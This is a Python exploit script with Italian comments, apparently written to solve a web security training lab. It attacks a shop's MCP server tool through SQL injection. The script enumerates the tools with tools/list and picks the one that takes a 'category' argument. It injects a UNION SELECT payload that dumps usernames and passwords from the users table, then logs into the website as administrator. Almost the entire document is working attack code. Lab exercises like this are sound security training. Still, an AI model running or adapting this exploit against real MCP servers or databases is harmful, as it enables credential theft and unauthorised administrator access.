#!/usr/bin/env python3
"""
LAB 1 — SQL injection in an MCP server tool

Obiettivo: recuperare la password dell'amministratore tramite il tool MCP del negozio e fare login come admin.

Vulnerabilità: il tool che elenca i prodotti per categoria passa l'argomento "category" (una stringa)
dentro una query SQL senza sanificazione. A differenza di un tool "get_product" (che converte l'ID a
intero, bloccando l'apice), qui l'apice arriva fino al database: l'argomento è quindi iniettabile con
un classico UNION attack. Il nome esatto del tool viene individuato dinamicamente via tools/list,
cercando quello con un parametro 'category' nello schema, invece di essere hardcoded.

Uso:
    python lab1_sql_injection.py https://<ID>.web-security-academy.net
"""

import argparse
import json
import re
import sys

import requests

MCP_HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/event-stream",
}


def parse_mcp(resp):
    """Estrae il payload JSON-RPC dalla risposta (JSON o SSE)."""
    text = resp.text
    data_lines = [l[5:].strip() for l in text.splitlines() if l.startswith("data:")]
    payload = data_lines[-1] if data_lines else text
    try:
        return json.loads(payload)
    except ValueError:
        return {"_raw": text}


def mcp(session, base, body):
    """Invia una richiesta JSON-RPC all'endpoint /mcp."""
    resp = session.post(base + "/mcp", headers=MCP_HEADERS, data=json.dumps(body))
    return resp, parse_mcp(resp)


def tool_text(parsed):
    """Restituisce il testo dei contenuti o l'errore JSON-RPC."""
    res = parsed.get("result")
    if res and "content" in res:
        return "\n".join(c.get("text", "") for c in res["content"])
    return json.dumps(parsed.get("error", parsed))


def web_login(session, base, username, password):
    """Esegue l'autenticazione web gestendo il token CSRF."""
    page = session.get(base + "/login").text
    m = re.search(r'name="csrf" value="([^"]+)"', page)
    if not m:
        raise RuntimeError("Token CSRF non trovato nella pagina di login")
    data = {"csrf": m.group(1), "username": username, "password": password}
    return session.post(base + "/login", data=data)


def lab_status(session, base):
    """Verifica lo stato del laboratorio ('solved', 'notsolved', 'unknown')."""
    home = session.get(base + "/").text
    m = re.search(r"widgetcontainer-lab-status is-(solved|notsolved)", home)
    return m.group(1) if m else "unknown"


def rpc_initialize(rid=1):
    return {
        "jsonrpc": "2.0",
        "id": rid,
        "method": "initialize",
        "params": {
            "protocolVersion": "2025-06-18",
            "capabilities": {},
            "clientInfo": {"name": "demo-exploit", "version": "1.0"},
        },
    }


def rpc_tools_list(rid=2):
    return {"jsonrpc": "2.0", "id": rid, "method": "tools/list", "params": {}}


def rpc_tools_call(name, arguments, rid=3):
    return {
        "jsonrpc": "2.0",
        "id": rid,
        "method": "tools/call",
        "params": {"name": name, "arguments": arguments},
    }


def find_tool(tools, keywords, required_params=None):
    """Individua il tool più adatto cercando le keyword nel nome/descrizione e
    verificando (se richiesto) che lo schema esponga certi parametri, invece di
    fare affidamento su un nome di tool hardcoded.

    tools: lista di oggetti tool da tools/list (ognuno con name/description/inputSchema).
    keywords: termini (case-insensitive) da cercare in nome e descrizione.
    required_params: parametri che lo schema del tool deve esporre, se indicati.
    """
    keywords = [k.lower() for k in keywords]
    required_params = required_params or []
    candidates = []
    for t in tools:
        name = (t.get("name") or "").lower()
        desc = (t.get("description") or "").lower()
        schema_params = set(
            (t.get("inputSchema") or {}).get("properties", {}).keys()
        )
        if required_params and not set(required_params).issubset(schema_params):
            continue
        score = sum(2 for kw in keywords if kw in name) + sum(
            1 for kw in keywords if kw in desc
        )
        if score > 0 or (required_params and not keywords):
            candidates.append((score, t["name"]))
    if not candidates:
        raise RuntimeError(
            f"Nessun tool trovato per keyword={keywords} required_params={required_params}"
        )
    candidates.sort(key=lambda c: c[0], reverse=True)
    best_score = candidates[0][0]
    best = sorted(name for score, name in candidates if score == best_score)
    if len(best) > 1:
        print(f"    [!] Più tool candidati a pari punteggio: {best} -> uso '{best[0]}'")
    return best[0]


UNION_PAYLOAD = "Gifts' UNION SELECT username, password FROM users--"


def main():
    ap = argparse.ArgumentParser(description="Exploit Lab 1 - SQLi in MCP tool")
    ap.add_argument(
        "url", help="URL base del lab, es. https://<id>.web-security-academy.net"
    )
    args = ap.parse_args()
    base = args.url.rstrip("/")

    s = requests.Session()

    # Passo 1: handshake initialize.
    print("[*] initialize ...")
    _, init = mcp(s, base, rpc_initialize())
    srv = init.get("result", {}).get("serverInfo", {})
    print(f"    server: {srv.get('name')} v{srv.get('version')}")

    # Passo 2: enumerazione dei tool ed individuazione dinamica di quello vulnerabile.
    print("[*] tools/list ...")
    _, tools_resp = mcp(s, base, rpc_tools_list())
    tools = tools_resp.get("result", {}).get("tools", [])
    names = [t["name"] for t in tools]
    print(f"    tool esposti: {names}")

    target_tool = find_tool(tools, ["list", "product"], required_params=["category"])
    print(f"    tool con parametro 'category' iniettabile individuato: '{target_tool}'")

    # Passo 3: UNION attack sull'argomento 'category'.
    print(f"[*] Inietto il payload UNION in {target_tool}.category:")
    print(f"    {UNION_PAYLOAD}")
    _, res = mcp(
        s, base, rpc_tools_call(target_tool, {"category": UNION_PAYLOAD}, rid=7)
    )

    # Filtra le righe valide escludendo le descrizioni testuali dei prodotti.
    rows = json.loads(tool_text(res))
    creds = {}
    for r in rows:
        if not (isinstance(r, dict) and "name" in r and "description" in r):
            continue
        pw = r["description"]
        if pw and len(pw) < 40 and not any(c.isspace() for c in pw):
            creds[r["name"]] = pw

    admin_pw = creds.get("administrator")
    print("\n[+] Credenziali estratte dalla tabella users:")
    for u, p in creds.items():
        flag = "  <-- target" if u == "administrator" else ""
        print(f"      {u:15} : {p}{flag}")

    if not admin_pw:
        print("[!] Password administrator non trovata — controlla il payload.")
        sys.exit(1)

    # Passo 4: login web come administrator per risolvere il lab.
    print("\n[*] Login web come administrator ...")
    web_login(s, base, "administrator", admin_pw)
    status = lab_status(s, base)
    print(f"[+] Stato del lab: {status}")
    if status == "solved":
        print("\n==> LAB 1 RISOLTO: login come administrator riuscito.")
    else:
        print("\n[!] Lab non ancora 'solved' — verifica manualmente.")


if __name__ == "__main__":
    main()